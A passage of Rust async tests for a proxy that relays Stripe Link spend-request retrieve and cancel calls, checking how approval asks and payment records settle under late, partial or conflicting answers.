    let ran = IntegrationRunOutput { exit_code: Some(0), stdout: json!([printed]).to_string(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 9, live_view_url: None };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
}

/// Two calls on the world's thread for a request that has an ask open: one
/// prints a yes too short to go by, so the hub looks for itself, and the
/// other, printing `printed` from before that yes, waits its turn meanwhile. The
/// two calls, and the look.
async fn link_late_behind_a_look(w: &mut World, id: &str, printed: &Value) -> (String, String, IntegrationOrder) {
    let looking = link_retrieve(w, id).await;
    w.studio_runs_for(&looking, &json!([{ "id": id, "status": "approved" }]).to_string()).await;
    let look = tokio::time::timeout(QUICK, w.studio.until("the hub's own look", order_of)).await.expect("the hub looks");
    assert_eq!(argv_of(&look), words(&["spend-request", "retrieve", id, "--format", "json"]));
    let late = link_retrieve(w, id).await;
    w.studio_runs_for(&late, &json!([printed]).to_string()).await;
    tokio::time::sleep(Duration::from_millis(500)).await;
    (looking, late, look)
}

/// Word that a request waits, come once Link's yes has settled its ask,
/// having waited its turn behind the look that found that yes or simply
/// late, on the thread that asked or another: it is of the one ask, asks
/// nothing again, leaves the payment resolved, and nothing follows it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_late_word_that_a_settled_link_request_waits_asks_and_reopens_nothing() {
    let mut w = link_world("integrations-proxy-link-late").await;
    let id = "lsrq_450";
    let pending = link_pending(id, &json!(2_500), "usd");
    let ran = link_call(&mut w, "retrieve", id, pending.clone()).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    let settled = |w: &mut World, told: &Value| {
        assert_eq!(link_asks(w, id), 1, "asked once: {told}");
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&ask, &action), "{told}");
        assert!(told.get("pill_auto_resume").is_none() && told.get("pill_hold").is_none(), "nothing to wait on: {told}");
        let row = link_row(w, "ask", &ask);
        assert_eq!((row["parts"][0]["answer"]["value"]["kind"].as_str(), row["parts"][0]["answer"]["through"].as_str()), (Some("yes"), Some("payment_provider")), "{row}");
        assert_eq!(link_row(w, "outward_action", &action)["status"], "resolved");
    };

    let (looking, late, look) = link_late_behind_a_look(&mut w, id, &link_pending(id, &json!(2_500), "usd")).await;
    link_ran(&mut w, &look, &json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    for told in link_results(&mut w, &mut HashMap::new(), &[&looking, &late]).await {
        settled(&mut w, &told);
    }
    // With no call to overlap, and then on another thread.
    let told = link_call(&mut w, "retrieve", id, pending.clone()).await;
    settled(&mut w, &told);
    link_second_thread(&mut w).await;
    let told = link_call(&mut w, "retrieve", id, pending).await;
    settled(&mut w, &told);
    link_left_alone(&mut w, "nothing follows an answered request").await;
}

/// What leaves out that it waits on the member (`--filter-output`), or its
/// status whole, is as late a word once the request's ask is answered: it is
/// of that ask, and its payment stays as it ended, whether the word waited
/// its turn behind the look that found the end or came after it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_short_late_word_leaves_a_settled_link_payment_as_it_ended() {
    let mut w = link_world("integrations-proxy-link-short-late").await;
    let approved = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    let short = |id: &str, status: &str| json!({ "id": id, "status": status });
    let stays = |w: &mut World, asked: &Value, told: &Value, ended: &str| {
        let action = link_row(w, "outward_action", &asked["pill_outward_id"]);
        assert_eq!(action["status"], ended, "{told}: {action}");
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&asked["pill_ask_id"], &asked["pill_outward_id"]), "{told}");
        assert!(told.get("pill_auto_resume").is_none() && told.get("pill_hold").is_none(), "nothing to wait on: {told}");
    };

    let id = "lsrq_452";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let (looking, late, look) = link_late_behind_a_look(&mut w, id, &short(id, "pending_approval")).await;
    link_ran(&mut w, &look, &approved(id)).await;
    let ran = link_results(&mut w, &mut HashMap::new(), &[&looking, &late]).await;
    stays(&mut w, &asked, &ran[1], "resolved");

    for (id, end, ended) in [("lsrq_453", approved("lsrq_453"), "resolved"), ("lsrq_454", short("lsrq_454", "expired"), "cancelled")] {
        let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        link_call(&mut w, "retrieve", id, end).await;
        assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], ended);
        for late in [short(id, "pending_approval"), json!({ "id": id }), short(id, "requires_action")] {
            let told = link_call(&mut w, "retrieve", id, late).await;
            stays(&mut w, &asked, &told, ended);
        }
        assert_eq!(link_asks(&mut w, id), 1, "asked once");
    }
    link_left_alone(&mut w, "nothing follows an answered request").await;
}

/// A cancel that ended well and printed no status, once the request's ask is
/// answered: the hub looks at Link before the payment is called cancelled.
/// One Link let through stays resolved, and so it does when Link cannot be
/// asked; one Link did cancel is cancelled.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cancel_that_says_nothing_never_cancels_a_settled_link_payment() {
    let mut w = link_world("integrations-proxy-link-cancel-late").await;
    let id = "lsrq_455";
    let approved = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    link_call(&mut w, "retrieve", id, approved.clone()).await;
    for (seen, stands) in [(approved, "resolved"), (Value::Null, "resolved"), (json!({ "id": id, "status": "canceled" }), "cancelled")] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "cancel", id, "--format", "json"] })).await;
        w.studio_runs_for(&call, &json!([{ "id": id }]).to_string()).await;
        let look = tokio::time::timeout(QUICK, link_says(&mut w, &seen)).await.expect("the hub looks");
        assert_eq!(argv_of(&look), words(&["spend-request", "retrieve", id, "--format", "json"]));
        let told: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
        let action = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
        assert_eq!((action["status"].as_str(), &told["pill_outward_id"]), (Some(stands), &asked["pill_outward_id"]), "Link said {seen}: {told}");
        assert!(told.get("pill_auto_resume").is_none(), "nothing to wait on: {told}");
    }
    assert_eq!(link_asks(&mut w, id), 1, "asked once");
}

/// A request whose lapse is not said, so its ask is followed for as long as
/// a watch is: what the thread was told, and the hub's first look at Link,
/// still out.
async fn link_followed(w: &mut World, id: &str) -> (Value, IntegrationOrder) {
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending.as_object_mut().unwrap().remove("expires_at");
    let asked = link_call(w, "retrieve", id, pending).await;
    assert_eq!(asked["pill_auto_resume"], true, "{asked}");
    let look = link_looks(w, id, "the follow's look").await;
    (asked, look)
}

/// The thread's `retrieve <id>` told to print less, Link printing `short` to
/// it, and `meanwhile` to any look of the hub's own that comes before it: what
/// the thread is told.
async fn link_short_word(w: &mut World, id: &str, short: &Value, meanwhile: &Value) -> Value {
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "retrieve", id, "--filter-output", "id,status", "--format", "json"] })).await;
    loop {
        let order = tokio::time::timeout(QUICK, w.studio.until("the call's run", order_of)).await.expect("the studio is asked");
        let calls = argv_of(&order).iter().any(|word| word == "--filter-output");
        link_ran(w, &order, if calls { short } else { meanwhile }).await;
        if calls {
            break;
        }
    }
    serde_json::from_str(&w.result(&call).await.content).unwrap()
}

/// The hub's own next look at request `id`, not answered yet.
async fn link_looks(w: &mut World, id: &str, why: &str) -> IntegrationOrder {
    let look = tokio::time::timeout(Duration::from_secs(20), w.studio.until("the hub's look", order_of)).await.unwrap_or_else(|_| panic!("the hub never looked: {why}"));
    assert_eq!(argv_of(&look), words(&["spend-request", "retrieve", id, "--format", "json"]), "{why}");
    look
}

/// A followed request printed short of what it waits on (`--filter-output
/// id,status`), on the thread that asked or another, waits all the same: its
/// ask is followed on and its thread told so, what the short word left out
/// comes back on the ask with the next look, and Link's yes settles it by
/// itself.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_short_word_that_a_followed_link_request_waits_leaves_it_followed() {
    let mut w = link_world("integrations-proxy-link-short-followed").await;
    let id = "lsrq_458";
    let mut step_up = link_pending(id, &json!(2_500), "usd");
    step_up.as_object_mut().unwrap().remove("expires_at");
    step_up["status"] = json!("requires_action");
    step_up["next_action"] = json!({ "type": "ssn_verification", "display_message": "Verify who you are." });
    let (asked, mut look) = link_followed(&mut w, id).await;
    let ask = asked["pill_ask_id"].clone();
    let first = w.thread.clone();
    let second = {
        link_second_thread(&mut w).await;
        std::mem::replace(&mut w.thread, first.clone())
    };
    let shorts = [(json!({ "id": id, "status": "pending_approval" }), &first), (json!({ "id": id }), &first), (json!({ "id": id, "status": "requires_action" }), &second)];
    for (short, thread) in shorts {
        link_ran(&mut w, &look, &step_up).await;
        wait("the ask says what it waits on", QUICK, || (link_row(&mut w, "ask", &ask)["parts"][0]["spec"]["next_action"]["kind"] == "ssn_verification").then_some(()));
        w.thread = thread.clone();
        let told = link_short_word(&mut w, id, &short, &step_up).await;
        assert_eq!((&told["pill_ask_id"], told["pill_auto_resume"].as_bool(), told.get("pill_hold")), (&ask, Some(*thread == first), None), "{short}: {told}");
        look = link_looks(&mut w, id, &format!("after {short}")).await;
    }
    link_ran(&mut w, &look, &json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    let row = wait("the ask settled", QUICK, || Some(link_row(&mut w, "ask", &ask)).filter(|row| row["state"] == "answered"));
    assert_eq!(row["parts"][0]["answer"]["value"]["kind"], "yes", "{row}");
    wait("its payment", QUICK, || Some(link_row(&mut w, "outward_action", &asked["pill_outward_id"])).filter(|row| row["status"] == "resolved"));
    assert_eq!(link_asks(&mut w, id), 1, "asked once");
    link_left_alone(&mut w, "nothing follows an answered request").await;
}

/// A final status the record did not take is owed to its ask still when a
/// short word that the request waits comes late: it is sent again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_short_late_word_never_drops_a_final_link_status_owed_to_its_ask() {
    let mut w = link_world("integrations-proxy-link-short-owed").await;
    let id = "lsrq_459";
    let yes = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let ask = asked["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let busy = AskBusy::of(&w, &ask);
    assert_eq!(link_call(&mut w, "retrieve", id, yes.clone()).await["pill_auto_resume"], true, "sent again");
    let told = link_call(&mut w, "retrieve", id, json!({ "id": id, "status": "pending_approval" })).await;
    assert_eq!((&told["pill_ask_id"], told["pill_auto_resume"].as_bool()), (&ask, Some(true)), "{told}");
    busy.over();
    // A yes found while an end is owed is asked about twice.
    for _ in 0..2 {
        let look = link_looks(&mut w, id, "a final status is owed").await;
        link_ran(&mut w, &look, &yes).await;
    }
    let row = wait("the ask answered", QUICK, || Some(link_row(&mut w, "ask", &ask)).filter(|row| row["state"] == "answered"));
    assert_eq!(row["parts"][0]["answer"]["value"]["kind"], "yes", "{row}");
}

/// Link's yes read before the request was cancelled, and told after it: the
/// hub asks Link again before a payment called cancelled is called anything
/// else, and leaves it so when Link says the same, or cannot be asked. It is
/// so of the follow's look, of the member's check of an ask answered yes
/// before the cancel, and of a call of another thread's.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_from_before_a_cancel_never_resolves_the_cancelled_payment() {
    let mut w = link_world("integrations-proxy-link-stale-yes").await;
    let approved = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    let canceled = |id: &str| json!({ "id": id, "status": "canceled" });
    let stays = |w: &mut World, asked: &Value, answer: &str, why: &str| {
        let action = link_row(w, "outward_action", &asked["pill_outward_id"]);
        assert_eq!(action["status"], "cancelled", "{why}: {action}");
        let row = link_row(w, "ask", &asked["pill_ask_id"]);
        assert_eq!((row["state"].as_str(), row["parts"][0]["answer"]["value"]["kind"].as_str()), (Some("answered"), Some(answer)), "{why}: {row}");
    };

    for (id, again) in [("lsrq_480", canceled("lsrq_480")), ("lsrq_481", Value::Null)] {
        let (asked, look) = link_followed(&mut w, id).await;
        let told = link_call(&mut w, "cancel", id, canceled(id)).await;
        assert_eq!(told["pill_outward_id"], asked["pill_outward_id"], "{told}");
        stays(&mut w, &asked, "no", "cancelled");
        link_ran(&mut w, &look, &approved(id)).await;
        let order = tokio::time::timeout(Duration::from_secs(10), link_says(&mut w, &again)).await;
        tokio::time::sleep(Duration::from_secs(1)).await;
        stays(&mut w, &asked, "no", "after the follow's look");
        assert_eq!(argv_of(&order.expect("Link is asked again")), words(&["spend-request", "retrieve", id, "--format", "json"]));
    }

    // Approved, and cancelled after: its ask keeps the yes.
    let id = "lsrq_482";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let checked = link_check(&w, asked["pill_ask_id"].as_str().unwrap());
    let look = link_looks(&mut w, id, "the member's check").await;
    link_call(&mut w, "retrieve", id, approved(id)).await;
    assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], "resolved");
    link_call(&mut w, "cancel", id, canceled(id)).await;
    stays(&mut w, &asked, "yes", "cancelled");
    link_ran(&mut w, &look, &approved(id)).await;
    link_says(&mut w, &canceled(id)).await;
    let output = checked.await.unwrap().expect("checked")["output"].clone();
    assert_eq!((output["approval_status"].as_str(), output["settled"].as_bool()), (Some("canceled"), Some(true)), "{output}");
    stays(&mut w, &asked, "yes", "after the member's check");

    // Printed whole to another thread, and told late.
    link_second_thread(&mut w).await;
    for (again, hold) in [(canceled(id), "not_approved"), (Value::Null, "yes_unconfirmed")] {
        let told = if again.is_null() { link_call_unseen(&mut w, id, approved(id)).await } else { link_call_looked_into(&mut w, "retrieve", id, approved(id), again).await };
        assert_eq!((&told["pill_outward_id"], told.get("pill_auto_resume"), told["pill_hold"].as_str()), (&asked["pill_outward_id"], None, Some(hold)), "the yes it printed is none: {told}");
        stays(&mut w, &asked, "yes", "after another thread's call");
    }
}

/// A payment a thread called cancelled is no word of Link's: Link asked
/// again, and saying yes, answers the ask and resolves it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_told_twice_resolves_a_payment_only_a_thread_called_cancelled() {
    let mut w = link_world("integrations-proxy-link-forged-cancel").await;
    for (id, checks) in [("lsrq_483", false), ("lsrq_484", true)] {
        let yes = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
        let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        link_left_alone(&mut w, "its watch ended at its first look").await;
        link_marked_cancelled(&mut w, &asked["pill_outward_id"]).await;
        if checks {
            assert_eq!(link_checked(&mut w, &asked["pill_ask_id"], &[yes.clone(), yes]).await, ("approved".to_owned(), true));
        } else {
            link_call_looked_into(&mut w, "retrieve", id, yes.clone(), yes).await;
        }
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
        assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], "resolved");
    }
}

/// A follow whose time is up while its look is still out is over, though its
/// task has not woken to end it: a short word that the request waits is no
/// more followed by it, so the hub looks for itself, and Link's own whole word
/// is followed for as long as it says, and no longer.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_short_word_never_brings_back_a_link_follow_whose_time_is_up() {
    let mut w = link_world("integrations-proxy-link-short-lapsed").await;
    let id = "lsrq_485";
    // Ten seconds left: one look comes, and is not answered by then.
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending["expires_at"] = json!(now_ms() - 20_000);
    let asked = link_call(&mut w, "retrieve", id, pending.clone()).await;
    let up = tokio::time::Instant::now() + Duration::from_secs(12);
    let look = link_looks(&mut w, id, "the follow's look").await;
    tokio::time::sleep_until(up).await;
    let told = link_call_looked_into(&mut w, "retrieve", id, json!({ "id": id, "status": "pending_approval" }), pending.clone()).await;
    assert_eq!((&told["pill_ask_id"], told["pill_auto_resume"].as_bool()), (&asked["pill_ask_id"], Some(true)), "followed anew: {told}");
    link_ran(&mut w, &look, &pending).await;
    link_left_alone(&mut w, "its time is up").await;
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["state"], "open");
}

/// Link's yes that meets a payment called cancelled, its ask still open, and
/// that Link then cannot be asked about again: it is asked after for a while
/// yet, though the request's own time ends before the next look.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_that_could_not_be_checked_again_is_asked_after_past_its_lapse() {
    let mut w = link_world("integrations-proxy-link-recheck-owed").await;
    let id = "lsrq_486";
    let yes = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    // Ten seconds left: one look, and a failed one puts the next off past it.
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending["expires_at"] = json!(now_ms() - 20_000);
    let asked = link_call(&mut w, "retrieve", id, pending).await;
    let look = link_looks(&mut w, id, "the follow's look").await;
    link_marked_cancelled(&mut w, &asked["pill_outward_id"]).await;
    link_ran(&mut w, &look, &yes).await;
    let again = link_says(&mut w, &Value::Null).await;
    assert_eq!(argv_of(&again), words(&["spend-request", "retrieve", id, "--format", "json"]));
    for why in ["the check is owed", "a yes found while an end is owed is asked about twice"] {
        let look = link_looks(&mut w, id, why).await;
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["state"], "open", "{why}");
        assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], "cancelled", "{why}");
        link_ran(&mut w, &look, &yes).await;
    }
    wait("the ask answered", QUICK, || (link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"] == "yes").then_some(()));
    wait("its payment", QUICK, || (link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"] == "resolved").then_some(()));
}

/// A followed request, the hub's look at it still out, and the thread's cancel
/// of it that said nothing and that the hub could not look into: what the
/// thread was first told, and that look.
async fn link_cancel_unconfirmed(w: &mut World, id: &str) -> (Value, IntegrationOrder) {
    let (asked, look) = link_followed(w, id).await;
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "cancel", id, "--format", "json"] })).await;
    w.studio_runs_for(&call, &json!([{ "id": id }]).to_string()).await;
    link_says(w, &Value::Null).await;
    let told: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!((&told["pill_ask_id"], told["pill_auto_resume"].as_bool()), (&asked["pill_ask_id"], Some(true)), "asked after still: {told}");
    (asked, look)
}

/// A cancel that said nothing, and that the hub could not look into, may have
/// been taken: a yes of Link's read before it, and told after, is asked about
/// again before it answers anything.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_from_before_an_unconfirmed_cancel_answers_nothing() {
    let mut w = link_world("integrations-proxy-link-cancel-owed").await;
    let id = "lsrq_487";
    let (asked, look) = link_cancel_unconfirmed(&mut w, id).await;
    link_ran(&mut w, &look, &json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    let again = tokio::time::timeout(Duration::from_secs(10), link_says(&mut w, &json!({ "id": id, "status": "canceled" }))).await;
    let row = wait("the ask answered", QUICK, || Some(link_row(&mut w, "ask", &asked["pill_ask_id"])).filter(|row| row["state"] == "answered"));
    assert_eq!(row["parts"][0]["answer"]["value"]["kind"], "no", "{row}");
    assert_eq!(argv_of(&again.expect("Link is asked again")), words(&["spend-request", "retrieve", id, "--format", "json"]));
    wait("its payment", QUICK, || (link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"] == "cancelled").then_some(()));
}

/// The same yes, printed whole by a thread's own call: Link is asked again
/// before it answers anything, and the thread is told that it is none. With
/// Link not to be asked it is asked after still; once Link says the cancel was
/// taken, that is what the ask and its payment say.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_link_yes_from_before_an_unconfirmed_cancel_answers_nothing() {
    let mut w = link_world("integrations-proxy-link-cancel-owed-call").await;
    let id = "lsrq_488";
    // The hub's own look stays out, so only the thread's call says anything.
    let (asked, _look) = link_cancel_unconfirmed(&mut w, id).await;
    let yes = json!([{ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" }]).to_string();
    for (again, hold, resumes, state, answer, status) in [(Value::Null, "yes_unconfirmed", Some(true), "open", None, "open"), (json!({ "id": id, "status": "canceled" }), "not_approved", None, "answered", Some("no"), "cancelled")] {
        let call = link_retrieve(&mut w, id).await;
        w.studio_runs_for(&call, &yes).await;
        let look = tokio::time::timeout(Duration::from_secs(10), link_says(&mut w, &again)).await;
        let told: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
        let row = link_row(&mut w, "ask", &asked["pill_ask_id"]);
        assert_eq!((row["state"].as_str(), row["parts"][0]["answer"]["value"]["kind"].as_str()), (Some(state), answer), "Link said {again}: {row}");
        assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], status, "Link said {again}");
        assert_eq!((told["pill_hold"].as_str(), told["pill_auto_resume"].as_bool()), (Some(hold), resumes), "Link said {again}: {told}");
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&asked["pill_ask_id"], &asked["pill_outward_id"]), "{told}");
        assert_eq!(argv_of(&look.expect("Link is asked again")), words(&["spend-request", "retrieve", id, "--format", "json"]));
    }
}

/// An ask of `id` for 25.00, its yes from Link held as `amount` and `currency`
/// cannot be read or are other terms (`why`), and the thread's cancel of it
/// that said nothing and that the hub could not look into: what the thread was
/// told of each.
async fn link_cancel_unconfirmed_on_hold(w: &mut World, id: &str, amount: Value, currency: &str, why: &str) -> (Value, Value) {
    let asked = link_call(w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let held = link_call(w, "retrieve", id, json!({ "id": id, "status": "approved", "amount": amount, "currency": currency })).await;
    assert_eq!((held["pill_hold"].as_str(), held.get("pill_auto_resume")), (Some(why), None), "{held}");
    (asked, link_cancel_unseen(w, id).await)
}

/// The thread's cancel of `id` that said nothing, the hub's look after it
/// failing: what the thread is told.
async fn link_cancel_unseen(w: &mut World, id: &str) -> Value {
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "cancel", id, "--format", "json"] })).await;
    w.studio_runs_for(&call, &json!([{ "id": id }]).to_string()).await;
    let look = link_says(w, &Value::Null).await;
    assert_eq!(argv_of(&look), words(&["spend-request", "retrieve", id, "--format", "json"]));
    serde_json::from_str(&w.result(&call).await.content).unwrap()
}

/// A request's ask, answered `no` by Link's word, and its payment cancelled.
fn link_ended(w: &mut World, asked: &Value) {
    let row = wait("the ask answered", QUICK, || Some(link_row(w, "ask", &asked["pill_ask_id"])).filter(|row| row["state"] == "answered"));
    assert_eq!((row["parts"][0]["answer"]["value"]["kind"].as_str(), row["parts"][0]["answer"]["through"].as_str()), (Some("no"), Some("payment_provider")), "{row}");
    wait("its payment", QUICK, || (link_row(w, "outward_action", &asked["pill_outward_id"])["status"] == "cancelled").then_some(()));
}

/// A cancel that said nothing, and that the hub could not look into, of a
/// request whose yes is held for what cannot be read: it is asked after, and a
/// whole yes from before it, which would lift that hold, is asked about again
/// first, whether a thread or the hub's own look brings it. No word that it
/// waits, nor another look that fails, ends that.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_from_before_an_unconfirmed_cancel_never_lifts_a_hold() {
    let mut w = link_world("integrations-proxy-link-cancel-owed-held").await;
    let approved = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    let canceled = |id: &str| json!({ "id": id, "status": "canceled" });
    for (id, amount, currency, why, by_thread) in [("lsrq_510", json!("25.00"), "usd", "amount_unreadable", true), ("lsrq_511", json!(2_500), "dollars", "currency_unreadable", true), ("lsrq_512", json!("25.00"), "usd", "amount_unreadable", false)] {
        let (asked, told) = link_cancel_unconfirmed_on_hold(&mut w, id, amount, currency, why).await;
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"], told["pill_hold"].as_str(), told["pill_auto_resume"].as_bool()), (&asked["pill_ask_id"], &asked["pill_outward_id"], Some(why), Some(false)), "asked after, and no promise: {told}");
        // The hub's own look stays out while the thread speaks.
        let look = link_looks(&mut w, id, "the cancel is not confirmed").await;
        if by_thread {
            for late in [json!({ "id": id, "status": "pending_approval" }), link_pending(id, &json!(2_500), "usd")] {
                let told = link_call(&mut w, "retrieve", id, late).await;
                assert_eq!((told["pill_hold"].as_str(), told["pill_auto_resume"].as_bool()), (Some(why), Some(false)), "asked after still: {told}");
            }
            let told = link_call_unseen(&mut w, id, approved(id)).await;
            assert_eq!((told["pill_hold"].as_str(), told["pill_auto_resume"].as_bool()), (Some(why), Some(false)), "asked after still: {told}");
            link_held(&mut w, &asked["pill_ask_id"], why);
            assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], "open");
            let told = link_call_looked_into(&mut w, "retrieve", id, approved(id), canceled(id)).await;
            assert_eq!((told["pill_hold"].as_str(), told.get("pill_auto_resume")), (Some("not_approved"), None), "{told}");
        } else {
            link_ran(&mut w, &look, &approved(id)).await;
            let again = tokio::time::timeout(Duration::from_secs(3), link_says(&mut w, &canceled(id))).await.expect("Link is asked again");
            assert_eq!(argv_of(&again), words(&["spend-request", "retrieve", id, "--format", "json"]));
        }
        link_ended(&mut w, &asked);
    }
}

/// That follow of a held ask ends with the hub's next look, once Link says the
/// request waits still, and the hold stays; but not with a look that was out
/// as the cancel was told, which may be older than it. One held for other
/// terms, which no yes lifts, has none.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_unconfirmed_cancel_of_a_held_link_request_is_asked_after_until_link_says() {
    let mut w = link_world("integrations-proxy-link-cancel-owed-ends").await;
    let why = "amount_unreadable";
    let id = "lsrq_513";
    let pending = link_pending(id, &json!(2_500), "usd");
    let (asked, _) = link_cancel_unconfirmed_on_hold(&mut w, id, json!("25.00"), "usd", why).await;
    let look = link_looks(&mut w, id, "the cancel is not confirmed").await;
    link_ran(&mut w, &look, &pending).await;
    link_left_alone(&mut w, "Link says it waits still").await;
    link_held(&mut w, &asked["pill_ask_id"], why);
    assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], "open");

    // The member's check, its look out as the thread cancels.
    let checked = link_check(&w, asked["pill_ask_id"].as_str().unwrap());
    let look = link_looks(&mut w, id, "the member's check").await;
    assert_eq!(link_cancel_unseen(&mut w, id).await["pill_auto_resume"], false);
    link_ran(&mut w, &look, &pending).await;
    let output = checked.await.unwrap().expect("checked")["output"].clone();
    assert_eq!((output["approval_status"].as_str(), output["settled"].as_bool()), (Some("requires_action"), Some(false)), "{output}");
    let look = link_looks(&mut w, id, "the cancel is not confirmed by an older look").await;
    link_ran(&mut w, &look, &json!({ "id": id, "status": "canceled" })).await;
    link_ended(&mut w, &asked);

    let (asked, told) = link_cancel_unconfirmed_on_hold(&mut w, "lsrq_514", json!(3_000), "usd", "terms_changed").await;
    assert_eq!((told["pill_hold"].as_str(), told.get("pill_auto_resume")), (Some("terms_changed"), None), "{told}");
    link_left_alone(&mut w, "it waits on the member").await;
    link_held(&mut w, &asked["pill_ask_id"], "terms_changed");
}

/// A held request whose unconfirmed cancel is asked after already, the hub's
/// follow of it asking Link, and a second such cancel told meanwhile: that look
/// may be older than it, so it ends nothing, and the yes the next one brings is
/// asked about again before it lifts the hold.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_second_unconfirmed_cancel_is_asked_after_past_the_follows_look() {
    let mut w = link_world("integrations-proxy-link-cancel-again").await;
    for (id, amount, currency, why) in [("lsrq_521", json!("25.00"), "usd", "amount_unreadable"), ("lsrq_522", json!(2_500), "dollars", "currency_unreadable")] {
        let (asked, _) = link_cancel_unconfirmed_on_hold(&mut w, id, amount, currency, why).await;
        let look = link_looks(&mut w, id, "the first cancel is not confirmed").await;
        assert_eq!(link_cancel_unseen(&mut w, id).await["pill_hold"], why);
        link_ran(&mut w, &look, &link_pending(id, &json!(2_500), "usd")).await;
        let look = link_looks(&mut w, id, "the second cancel is not confirmed by an older look").await;
        link_held(&mut w, &asked["pill_ask_id"], why);
        link_ran(&mut w, &look, &json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
        let again = tokio::time::timeout(Duration::from_secs(3), link_says(&mut w, &json!({ "id": id, "status": "canceled" }))).await.expect("Link is asked again");
        assert_eq!(argv_of(&again), words(&["spend-request", "retrieve", id, "--format", "json"]));
        link_ended(&mut w, &asked);
    }
}

/// The same with the member's check asking Link as the second cancel is told:
/// the check ends no follow, so a yes from before that cancel, which a thread
/// prints whole, is asked about again too.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_second_unconfirmed_cancel_is_asked_after_past_the_members_check() {
    let mut w = link_world("integrations-proxy-link-cancel-again-check").await;
    for (id, amount, currency, why) in [("lsrq_523", json!("25.00"), "usd", "amount_unreadable"), ("lsrq_524", json!(2_500), "dollars", "currency_unreadable")] {
        let (asked, _) = link_cancel_unconfirmed_on_hold(&mut w, id, amount, currency, why).await;
        // The follow's own look stays out: only the check and the thread speak.
        let _look = link_looks(&mut w, id, "the first cancel is not confirmed").await;
        let checked = link_check(&w, asked["pill_ask_id"].as_str().unwrap());
        let look = link_looks(&mut w, id, "the member's check").await;
        assert_eq!(link_cancel_unseen(&mut w, id).await["pill_hold"], why);
        link_ran(&mut w, &look, &link_pending(id, &json!(2_500), "usd")).await;
